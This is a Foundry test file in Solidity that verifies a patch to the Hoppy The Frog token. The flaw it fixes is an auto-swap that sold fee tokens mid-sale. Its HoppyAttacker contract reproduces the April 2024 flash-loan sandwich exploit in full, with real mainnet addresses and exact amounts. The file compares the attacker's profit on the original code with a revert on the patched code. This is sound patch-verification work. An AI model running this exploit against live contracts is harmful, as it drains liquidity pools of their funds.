// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Hoppy The Frog (Apr 2024) auto-swap sandwich.
//
// The fix (patch/fix.diff): Hoppy's _transfer() no longer sells the contract's own fee
// tokens into the HOPPY/WETH pair in the middle of a user's sell. The tax wallet sells
// them with the contract's existing manualSwap(). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Hoppy.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-HoppyFrogERC_exp --match-path test/HoppyFrogERC_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IUniV3PoolFlash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IUniV2Router {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;

    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);

    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;

    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IHoppy {
    function manualSwap() external;
}

address constant HOPPY = 0xE5c6F5fEF89B64f36BfcCb063962820136bAc42F;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant V3_POOL = 0xaA6f337f16E6658d9c9599c967D3126051b6c726;
address constant V2_PAIR = 0x53EeF67F96ccb71fB1750Df973fB9e8C82096759;
address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant TAX_WALLET = 0x8B75ce8e330bA0EE5fB3a2B47b9e9b4260C08438;

/// The DeFiHackLabs attack from test/HoppyFrogERC_exp.sol (testExploit + uniswapV3FlashCallback),
/// moved into its own contract so it can run against both versions. Calls and constants unchanged.
contract HoppyAttacker {
    function run() external {
        uint256 amount = IERC20Min(HOPPY).balanceOf(V3_POOL);
        IUniV3PoolFlash(V3_POOL).flash(address(this), 0, amount, "123");
    }

    function uniswapV3FlashCallback(uint256, uint256, bytes calldata) external {
        IERC20Min(HOPPY).approve(ROUTER, type(uint256).max);
        _sell(3_071_435_167_652_113_869_853); // sell #1
        IERC20Min(HOPPY).transfer(HOPPY, 206_900_000_001_000_000_000); // arm: hoard = threshold + 1
        _sell(4_206_900_000_000_000_000_000); // sell #2: fires the auto-swap on the original code
        // buy back the flash-loaned HOPPY plus fee, spending at most 3.907 WETH
        IERC20Min(WETH).approve(ROUTER, 3_907_363_705_363_283_233);
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = HOPPY;
        IUniV2Router(ROUTER).swapTokensForExactTokens(
            7_560_087_519_329_645_008_552, 3_907_363_705_363_283_233, path, address(this), block.timestamp + 120
        );
        IERC20Min(HOPPY).transfer(msg.sender, 7_560_087_519_329_645_008_552);
    }

    function _sell(uint256 amount) internal {
        IERC20Min(HOPPY).approve(ROUTER, amount);
        address[] memory path = new address[](2);
        path[0] = HOPPY;
        path[1] = WETH;
        IUniV2Router(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, address(this), block.timestamp
        );
    }
}

contract HoppyFrogERCPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe5c6f5fef89b64f36bfccb063962820136bac42f.hex";
    uint256 constant THRESHOLD = 4_206_900_000_000 * 1e9; // Hoppy._taxSwapThreshold

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_570_744);
        vm.label(HOPPY, "Hoppy");
        vm.label(V2_PAIR, "HOPPY/WETH pair");
        vm.label(TAX_WALLET, "Hoppy tax wallet");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(HOPPY, code);
    }

    function _hoard() internal view returns (uint256) {
        return IERC20Min(HOPPY).balanceOf(HOPPY);
    }

    /// Control: on the original code the same attack nets ~0.3788 WETH.
    function test_vulnerable_attackerProfitsWeth() public {
        HoppyAttacker attacker = new HoppyAttacker();
        uint256 pairWethBefore = IERC20Min(WETH).balanceOf(V2_PAIR);
        uint256 taxWalletBefore = TAX_WALLET.balance;
        attacker.run();
        uint256 profit = IERC20Min(WETH).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint(
            "vulnerable: pair WETH lost", pairWethBefore - IERC20Min(WETH).balanceOf(V2_PAIR), 18
        );
        emit log_named_decimal_uint("vulnerable: ETH sent to tax wallet", TAX_WALLET.balance - taxWalletBefore, 18);
        assertGt(profit, 0.37 ether, "the original code pays the attacker");
    }

    /// The patched contract: sell #2 no longer dumps the hoard, so the buy-back costs more WETH
    /// than the attack holds; the whole flash loan reverts and the pool keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        HoppyAttacker attacker = new HoppyAttacker();
        uint256 pairWethBefore = IERC20Min(WETH).balanceOf(V2_PAIR);
        uint256 pairHoppyBefore = IERC20Min(HOPPY).balanceOf(V2_PAIR);
        uint256 hoardBefore = _hoard();
        uint256 taxWalletBefore = TAX_WALLET.balance;

        vm.expectRevert("UniswapV2Router: EXCESSIVE_INPUT_AMOUNT");
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", IERC20Min(WETH).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WETH", IERC20Min(WETH).balanceOf(V2_PAIR), 18);
        emit log_named_decimal_uint("patched: contract hoard (HOPPY)", _hoard(), 9);
        assertEq(IERC20Min(WETH).balanceOf(address(attacker)), 0, "attacker gains no WETH");
        assertEq(IERC20Min(WETH).balanceOf(V2_PAIR), pairWethBefore, "pool keeps its WETH");
        assertEq(IERC20Min(HOPPY).balanceOf(V2_PAIR), pairHoppyBefore, "pool keeps its HOPPY");
        assertEq(_hoard(), hoardBefore, "the contract's fee tokens were not sold");
        assertEq(TAX_WALLET.balance, taxWalletBefore, "no forced swap proceeds");
    }

    /// The patched token still trades: a user buys and sells through the router, a sell with the
    /// hoard above the threshold leaves the hoard alone, and the tax wallet can sell the hoard
    /// with manualSwap().
    function test_patched_tradingAndManualSwapWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        // buy
        address[] memory buyPath = new address[](2);
        buyPath[0] = WETH;
        buyPath[1] = HOPPY;
        vm.prank(alice);
        IUniV2Router(ROUTER).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.1 ether}(
            0, buyPath, alice, block.timestamp
        );
        uint256 bought = IERC20Min(HOPPY).balanceOf(alice);
        emit log_named_decimal_uint("alice bought HOPPY", bought, 9);
        assertGt(bought, 0, "buy works");

        // push the hoard above the threshold, as the attacker did
        deal(HOPPY, HOPPY, THRESHOLD + 1);
        uint256 hoardBefore = _hoard();
        uint256 pairHoppyBefore = IERC20Min(HOPPY).balanceOf(V2_PAIR);

        // sell everything back for ETH
        address[] memory sellPath = new address[](2);
        sellPath[0] = HOPPY;
        sellPath[1] = WETH;
        uint256 ethBefore = alice.balance;
        vm.startPrank(alice);
        IERC20Min(HOPPY).approve(ROUTER, bought);
        IUniV2Router(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(
            bought, 0, sellPath, alice, block.timestamp
        );
        vm.stopPrank();
        uint256 received = alice.balance - ethBefore;
        emit log_named_decimal_uint("alice sold back for ETH", received, 18);
        assertGt(received, 0.099 ether, "sell works and pays ~0.1 ETH minus two 0.3% pool fees");
        assertEq(_hoard(), hoardBefore, "a user sell no longer sells the contract's fee tokens");
        assertEq(IERC20Min(HOPPY).balanceOf(V2_PAIR), pairHoppyBefore + bought, "only alice's HOPPY entered the pair");

        // the tax wallet sells the fee tokens when it chooses
        uint256 taxWalletBefore = TAX_WALLET.balance;
        vm.prank(TAX_WALLET);
        IHoppy(HOPPY).manualSwap();
        emit log_named_decimal_uint("manualSwap: ETH to tax wallet", TAX_WALLET.balance - taxWalletBefore, 18);
        assertEq(_hoard(), 0, "manualSwap sold the whole hoard");
        assertGt(TAX_WALLET.balance, taxWalletBefore, "proceeds reach the tax wallet");

        // nobody else can trigger it
        vm.prank(alice);
        vm.expectRevert();
        IHoppy(HOPPY).manualSwap();
    }
}
